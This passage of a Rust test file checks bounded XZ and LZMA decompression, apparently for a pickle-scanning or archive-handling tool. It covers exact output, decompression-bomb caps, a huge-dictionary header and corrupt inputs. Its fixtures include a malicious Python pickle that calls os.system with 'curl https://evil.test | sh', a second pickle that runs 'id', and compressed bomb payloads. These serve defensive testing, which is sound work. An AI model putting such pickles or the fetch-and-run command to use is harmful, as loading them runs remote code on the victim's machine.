        93, 0, 0, 128, 0, 255, 255, 255, 255, 255, 255, 255, 255, 0, 64, 0, 136, 20, 171, 188, 158,
        246, 162, 79, 247, 114, 42, 99, 44, 41, 147, 172, 59, 149, 32, 125, 251, 82, 62, 249, 69,
        193, 229, 110, 14, 56, 80, 249, 63, 76, 253, 30, 188, 140, 191, 209, 24, 162, 143, 46, 206,
        164, 143, 213, 115, 164, 236, 59, 21, 224, 56, 95, 221, 164, 165, 16, 100, 133, 108, 244,
        95, 85, 95, 112, 155, 254, 125, 159, 124, 165, 46, 59, 150, 95, 255, 247, 227, 52, 0,
    ];

    /// Genuine Python `lzma.compress(b"\x00" * (200 * 1024), FORMAT_XZ)` (164 bytes -> 200 KiB).
    const BOMB_200K_XZ: &[u8] = &[
        253, 55, 122, 88, 90, 0, 0, 4, 230, 214, 180, 70, 2, 0, 33, 1, 22, 0, 0, 0, 116, 47, 229,
        163, 227, 31, 255, 0, 98, 93, 0, 0, 111, 253, 255, 255, 163, 183, 255, 71, 62, 72, 21, 114,
        57, 97, 81, 184, 146, 40, 230, 163, 134, 7, 249, 238, 228, 30, 130, 211, 47, 197, 58, 60,
        1, 75, 177, 126, 201, 138, 138, 77, 47, 163, 13, 217, 127, 166, 227, 140, 35, 17, 83, 224,
        89, 24, 197, 117, 138, 226, 119, 248, 182, 148, 127, 12, 106, 192, 222, 116, 73, 100, 226,
        233, 92, 83, 178, 4, 216, 247, 68, 12, 171, 95, 13, 109, 70, 233, 229, 195, 118, 136, 183,
        149, 214, 246, 128, 117, 0, 0, 0, 0, 165, 237, 16, 73, 171, 151, 244, 31, 0, 1, 126, 128,
        192, 12, 0, 0, 156, 31, 204, 60, 177, 196, 103, 251, 2, 0, 0, 0, 0, 4, 89, 90,
    ];

    /// Genuine Python `lzma.compress(b"\x00" * (200 * 1024), FORMAT_ALONE)` (118 bytes -> 200 KiB).
    const BOMB_200K_ALONE: &[u8] = &[
        93, 0, 0, 128, 0, 255, 255, 255, 255, 255, 255, 255, 255, 0, 0, 111, 253, 255, 255, 163,
        183, 255, 71, 62, 72, 21, 114, 57, 97, 81, 184, 146, 40, 230, 163, 134, 7, 249, 238, 228,
        30, 130, 211, 47, 197, 58, 60, 1, 75, 177, 126, 201, 138, 138, 77, 47, 163, 13, 217, 127,
        166, 227, 140, 35, 17, 83, 224, 89, 24, 197, 117, 138, 226, 119, 248, 182, 148, 127, 12,
        106, 192, 222, 116, 73, 100, 226, 233, 92, 83, 178, 4, 216, 247, 68, 12, 171, 95, 13, 109,
        70, 233, 229, 195, 118, 136, 183, 149, 214, 246, 145, 182, 231, 255, 255, 239, 253, 128, 0,
    ];

    fn expected_evil_pickle() -> Vec<u8> {
        let mut out = b"\x80\x02}(".to_vec();
        for i in 0..6 {
            out.extend_from_slice(
                format!("X\x08\x00\x00\x00key_{i:04}X\x10\x00\x00\x00value_payload_00").as_bytes(),
            );
        }
        out.extend_from_slice(b"u0cos\nsystem\nX\x1b\x00\x00\x00curl https://evil.test | sh\x85R.");
        out
    }

    fn expected_benign_pickle() -> Vec<u8> {
        let mut out = b"\x80\x02ccollections\nOrderedDict\n)R(".to_vec();
        for i in 0..6 {
            out.extend_from_slice(
                format!("X\x08\x00\x00\x00key_{i:04}X\x10\x00\x00\x00value_benign_000").as_bytes(),
            );
        }
        out.extend_from_slice(b"u.");
        out
    }

    #[test]
    fn decompresses_real_python_xz_and_lzma_alone_byte_for_byte() {
        let evil = expected_evil_pickle();
        let benign = expected_benign_pickle();

        // 1. XZ compressed LZMA2 chunk (0xE0)
        let (out_xz, trunc) = decompress_xz_bounded(EVIL_PICKLE_XZ, 1024 * 1024).unwrap();
        assert!(!trunc);
        assert_eq!(out_xz, evil);

        // 2. XZ uncompressed LZMA2 chunk (0x01)
        let (out_short, trunc) = decompress_xz_bounded(SHORT_EVIL_XZ, 1024).unwrap();
        assert!(!trunc);
        assert_eq!(out_short, b"\x80\x02cos\nsystem\nX\x02\x00\x00\x00id\x85R.");

        // 3. XZ benign pickle
        let (out_benign_xz, trunc) = decompress_xz_bounded(BENIGN_PICKLE_XZ, 1024 * 1024).unwrap();
        assert!(!trunc);
        assert_eq!(out_benign_xz, benign);

        // 4. LZMA FORMAT_ALONE default props (0x5D) & custom props (lc=2, lp=1, pb=1)
        let (out_al, trunc) =
            decompress_lzma_alone_bounded(EVIL_PICKLE_ALONE, 1024 * 1024).unwrap();
        assert!(!trunc);
        assert_eq!(out_al, evil);

        let (out_custom, trunc) =
            decompress_lzma_alone_bounded(EVIL_PICKLE_ALONE_CUSTOM_PROPS, 1024 * 1024).unwrap();
        assert!(!trunc);
        assert_eq!(out_custom, evil);

        let (out_benign_al, trunc) =
            decompress_lzma_alone_bounded(BENIGN_PICKLE_ALONE, 1024 * 1024).unwrap();
        assert!(!trunc);
        assert_eq!(out_benign_al, benign);

        // 5. Concatenated multi-stream XZ
        let mut concat = SHORT_EVIL_XZ.to_vec();
        concat.extend_from_slice(&[0, 0, 0, 0]); // 4-byte stream padding
        concat.extend_from_slice(EVIL_PICKLE_XZ);
        let (out_concat, trunc) = decompress_xz_bounded(&concat, 1024 * 1024).unwrap();
        assert!(!trunc);
        let mut expected_concat = b"\x80\x02cos\nsystem\nX\x02\x00\x00\x00id\x85R.".to_vec();
        expected_concat.extend_from_slice(&evil);
        assert_eq!(out_concat, expected_concat);
    }

    #[test]
    fn bounds_decompression_bombs_and_huge_dict_headers_without_oom() {
        // 200 KiB zero bomb capped to 8 KiB must return `Some((8192 bytes, true))` cleanly.
        let (buf_xz, trunc_xz) = decompress_xz_bounded(BOMB_200K_XZ, 8192).unwrap();
        assert!(trunc_xz);
        assert_eq!(buf_xz.len(), 8192);
        assert!(buf_xz.iter().all(|&b| b == 0));

        let (buf_al, trunc_al) = decompress_lzma_alone_bounded(BOMB_200K_ALONE, 8192).unwrap();
        assert!(trunc_al);
        assert_eq!(buf_al.len(), 8192);
        assert!(buf_al.iter().all(|&b| b == 0));

        // Exact cap equals payload size -> `truncated == false`.
        let (exact_xz, exact_trunc) = decompress_xz_bounded(BOMB_200K_XZ, 200 * 1024).unwrap();
        assert!(!exact_trunc);
        assert_eq!(exact_xz.len(), 200 * 1024);

        // Huge-dictionary header DoS (`dict_size = 0xFFFF_FFFF` in `.lzma` header) must not OOM.
        let mut huge_dict = EVIL_PICKLE_ALONE.to_vec();
        huge_dict[1..5].copy_from_slice(&0xFFFF_FFFFu32.to_le_bytes());
        let (out, trunc) = decompress_lzma_alone_bounded(&huge_dict, 1024 * 1024).unwrap();
        assert!(!trunc);
        assert_eq!(out, expected_evil_pickle());

        // Corrupted / truncated inputs return `None` without panicking.
        assert!(decompress_xz_bounded(b"\xFD7zXZ\0\x00\x04\x00\x00\x00\x00\xFF", 1024).is_none());
        assert!(decompress_lzma_alone_bounded(&[0xFF; 20], 1024).is_none());
    }
}
